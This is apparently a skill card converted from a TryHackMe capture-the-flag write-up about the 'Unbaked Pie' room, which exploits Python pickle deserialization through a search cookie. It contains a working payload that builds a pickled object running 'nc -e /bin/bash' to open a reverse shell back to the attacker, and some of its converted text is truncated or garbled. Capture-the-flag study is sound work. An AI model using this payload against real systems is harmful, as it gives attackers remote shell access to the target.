---
id: challenge-unbaked-pie-9da424
name: Unbaked Pie
description: Enumeration revealed a single port, 5003. On that port was a website talking about pies and pickles, nice puns around python and the pickle serialization library. Sure enough, the search functionality would set a cookie with a pickle value. Exploiting this is a bit tricky, mainly because the website didn't respond to malformed cookies (it instead would crash generally if the search page is accessed via a GET). This deflected me for a bit, as I tried to find the right place where the cookie value was read. However, in actuality the value IS read on the GET /search, it just crashes anyway, so re
category: web
triggers: [unbaked pie, deserialization, tryhackme, unbaked, pie]
tools: [wget, netcat, python, file, hydra, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: chrispritchard-ctf-writeups-f5af3a767446
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Unbaked Pie

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-f5af3a767446.json` (`TECH-9AFF5BBA7208CCD1`)
**Source validation:** `imported`

## When to use

- Unbaked Pie
- deserialization
- TryHackMe

## Steps

### 1. Foothold

Enumeration revealed a single port, 5003. On that port was a website talking about pies and pickles, nice puns around python and the pickle serialization library. Sure enough, the search functionality would set a cookie with a pickle value. Exploiting this is a bit tricky, mainly because the website didn't respond to malformed cookies (it instead would crash generally if the search page is accessed via a GET). This deflected me for a bit, as I tried to find the right place where the cookie value

```python
import pickle
import base64
import os

class RCE:
    def __reduce__(self):
        cmd = ('nc -e /bin/bash {target_ip} 4444')
        return os.system, (cmd,)

if __name__ == '__main__':
    pickled = pickle.dumps(RCE())
    print(base64.urlsafe_b64encode(pickled))
```

**Expected:** revealed a single port, 5003.

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
